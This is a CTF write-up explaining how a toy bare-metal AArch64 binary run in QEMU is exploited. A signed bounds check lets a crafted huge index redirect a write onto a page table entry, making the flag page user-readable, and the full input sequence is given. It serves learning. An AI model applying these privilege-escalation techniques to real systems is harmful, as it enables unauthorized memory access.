# poni's pony barn — CTF Writeup

## Challenge overview

In this challenge I was given a small AArch64 ELF image together with helper scripts:

```text
rom_patched.elf
run.sh
serve.sh
Dockerfile
```

The binary was not a normal Linux executable. It was a bare-metal AArch64 image executed directly in QEMU.

```bash
file rom_patched.elf
```

Output:

```text
rom_patched.elf: ELF 64-bit LSB executable, ARM aarch64, version 1 (SYSV), statically linked, not stripped
```

<img width="867" height="77" alt="image" src="https://github.com/user-attachments/assets/efd8d1db-b2e8-4d94-8187-5d1eea3b9ff0" />


---

## First interaction with the program

After running the image, the program displayed a menu:

```text
~* welcome to poni's pony barn! *~
we have 256 ponies and they all need a friend!

1) pick a pony
2) name your pony
3) look at your pony
4) pet your pony
5) feed your pony
6) read pony's magic number
7) change pony's magic number
8) peek somewhere
9) sparkle dust
0) leave the barn :(
choose:
```

At first glance, the interesting options were:

```text
7) change pony's magic number
8) peek somewhere
9) sparkle dust
```

Option `8` looked especially suspicious because it suggested some kind of memory read option.

<img width="438" height="454" alt="image" src="https://github.com/user-attachments/assets/d27d6d34-2259-4535-9556-c87b9a9ce1e2" />


---

## Useful symbols

The binary was not stripped, so I could inspect symbols with `nm`:

```bash
nm -C rom_patched.elf
```

<img width="533" height="889" alt="image" src="https://github.com/user-attachments/assets/ba1c32be-5c61-447a-a76b-4d1148d2fcfa" />


The two most important addresses seemed to be:

```text
__barn    = 0x40020000
flag_data = 0x40023000
```

The pony array started at `0x40020000`, while the flag data was located at `0x40023000`.

The difference is:

```text
0x40023000 - 0x40020000 = 0x3000
```

This suggested that the flag was located relatively close in the memory to the pony storage area.

---

## Understanding option 8: `peek somewhere`

I disassembled the `safe_load` function using objdump:

<img width="847" height="108" alt="image" src="https://github.com/user-attachments/assets/8da5679c-ec29-4dca-8c20-8b261ece620b" />


This line:

```asm
ldr x0, [x0]
```

means that the function treats `x0` as an address and reads 8 bytes from it.

So option `8` effectively does this:

```text
user provides address → program reads 8 bytes from that address
```

I tried reading directly from `flag_data`:

<img width="377" height="321" alt="image" src="https://github.com/user-attachments/assets/f98d9a8a-14c5-446a-a031-b97029106309" />


where 1073885184 is a decimal representation of base-16 0x40023000

However, this returned:

```text
FAULT
```

So the flag page existed, but it was not accessible from user mode.



---

## Understanding option 9: `sparkle dust`

Option `9` performed syscall number `2` (found inside user_main): 

<img width="425" height="39" alt="image" src="https://github.com/user-attachments/assets/2a68f816-0a76-4d1c-9364-951cf2414ede" />


Inside `handle_syscall`, syscall `2` executed instructions:

<img width="1141" height="95" alt="image" src="https://github.com/user-attachments/assets/e70f89b4-b208-4563-a313-82152098f4b6" />

Which jump to the address 40001298 for syscall == 2 and execute instructions related to TLB invalidation:

<img width="423" height="99" alt="image" src="https://github.com/user-attachments/assets/1d4660f7-a4e9-4367-90d2-3b2fb25a952e" />


This means option `9` flushes the TLB.

The TLB is a cache for virtual-to-physical address translations. After modifying page tables, the CPU may still use old cached translations. Therefore, after modifying a page table entry, it is necessary to flush the TLB so the new mapping becomes active.

So option `9` was not the exploit by itself. It was needed after changing a page table entry.

---

## Analyzing pony selection

The key vulnerability was in option `1`, `pick a pony`.

Relevant disassembly from `user_main`:

<img width="533" height="79" alt="image" src="https://github.com/user-attachments/assets/8ea13959-99f6-49b3-8575-b8c8b7a6f890" />

This part of the assebly code checks if the number provided by user is greater than 255 (if so, jumps to 'invalid'). The `movz` instruction sets the starting point of the `__barn` array:

```text
0x40020000
```

The instruction:

```asm
add x19, x19, x0, lsl #4
```

means:

```text
x19 = 0x40020000 + (x0 << 4), where << 4 means multiplying by 16
```

Therefore each pony structure is 16 bytes long.

Normal pony addresses are:

```text
pony 0   → 0x40020000
pony 1   → 0x40020010
pony 2   → 0x40020020
...
pony 255 → 0x40020ff0
```

The valid pony array has 256 entries:

```text
256 * 16 = 4096 bytes = 0x1000
```

So the valid pony storage range is:

```text
0x40020000 - 0x40020fff
```



---

## The signed/unsigned bug

The program wanted to check whether the pony index was larger than `255`.

However, the comparison was signed.

That creates a signed/unsigned confusion bug. A value can be interpreted in two ways:

- as an unsigned integer: a large positive number,
- as a signed integer: a negative number if the highest bit is set.

The value I used was:

```text
9223372036854776081
```

In hexadecimal:

```text
0x8000000000000111
```

As an unsigned 64-bit value, this is a huge positive number.

But as a signed 64-bit value, the highest bit is set, so it is treated as a negative number.

Because the program used a signed comparison, it effectively thought:

```text
a negative number is not greater than 255
```

So the invalid huge index passed the range check.

---

## Why this exact large number was needed

The number did not only need to be large. It had to satisfy two conditions.

### Condition 1

It had to pass the broken signed comparison.

That means the highest bit had to be set, so the value would look negative in signed interpretation.

### Condition 2

After multiplication by 16, it had to place the `x19` pointer at a useful location.

The program calculated:

```text
x19 = 0x40020000 + pony_index * 16
```

Our goal was to point `x19` here:

```text
x19 = 0x40021110
```

because option `7` writes to [x19 + 8]:

<img width="485" height="82" alt="image" src="https://github.com/user-attachments/assets/4f0055b7-c8c1-412e-9adb-3ab8c6f47308" />


So if:

```text
x19 = 0x40021110
```

then option `7` writes to:

```text
0x40021118
```

This address corresponds to the page table entry I wanted to overwrite.

The chosen index was:

```text
0x8000000000000111
```

After shifting left by 4 bits:

```text
0x8000000000000111 << 4
```

Because registers are 64-bit, the result wraps around and the useful lower part becomes:

```text
0x1110
```

Therefore:

```text
x19 = 0x40020000 + 0x1110
x19 = 0x40021110
```

This is exactly the pointer position needed for the exploit.

---

## Overwriting the page table entry

Option `7`, `change pony's magic number`, writes the new magic value to:

```asm
str x0, [x19, #8]
```

Normally, `x19` points to a pony structure, so this changes the pony's magic number.

But after selecting the malicious pony index, `x19` no longer pointed to a real pony. It pointed near a page table entry.

I selected the crafted pony index:

<img width="334" height="251" alt="image" src="https://github.com/user-attachments/assets/f492e9fc-d89f-48f2-8541-c35ee3cdf0ea" />


Then used option `7` and wrote:

<img width="334" height="251" alt="image" src="https://github.com/user-attachments/assets/acd01c17-490b-40ec-b686-62e0539aa972" />


This value replaced the page table entry and made the flag page readable from user mode - but first I had to compute it. I analysed the `mmu_init ` function that was responsible for manually creating the page tables used by the challenge.
The interesting part was the block that created descriptors for memory around `0x40020000`, because `nm` showed that the flag was located at:

```text
flag_data = 0x40023000
```
After the first three instructors, the value of `x0` contained `0x60000040020743 `. Then the code added `0x1000` twice and added `0xfc0`, resulting in number `0x60000040023703`. 
<img width="498" height="152" alt="image" src="https://github.com/user-attachments/assets/34f8cef3-9aa7-44a4-bbc9-f0b6aa3c80c8" />

Now, I had to overwrite the original descriptor. According to the AArch64 descriptor layout below, 0x40 is bit 6, which belogns to the AP access-permission field. This filed controls whether the page can be accessed from user mode. I flipped the 0 byte to 4:
```text
0x60000040023703 →  0x60000040023743
```

<img width="1802" height="311" alt="image" src="https://github.com/user-attachments/assets/3eb221c1-1254-45dc-a3b5-f35e64f2a747" /> [source](https://developer.arm.com/documentation/102376/0200/Describing-memory-in-AArch64)


After that, I used option `9` to flush the TLB, so that the new permissions became active, and option `8` could read the flag page.

---

## Reading the flag

After overwriting the page table entry and flushing the TLB, option `8` could read from the flag page.

The flag address was:

```text
0x40023000
```

In decimal:

```text
1073885184
```

I read the flag in 8-byte chunks:

```text
0x40023000 = 1073885184
0x40023008 = 1073885192
0x40023010 = 1073885200
0x40023018 = 1073885208
0x40023020 = 1073885216
```

The exploit sequence was:

```text
1
9223372036854776081
7
27021598838110019
9
8
1073885184
8
1073885192
8
1073885200
8
1073885208
8
1073885216
```

On the remote instance, the program returned ASCII values in chunks. After combining, they created a flag:

Combining the ASCII chunks gives the final flag:

```text
BtSCTF{ponies_ponies_ponies_SWAGGGGG!!!}
```
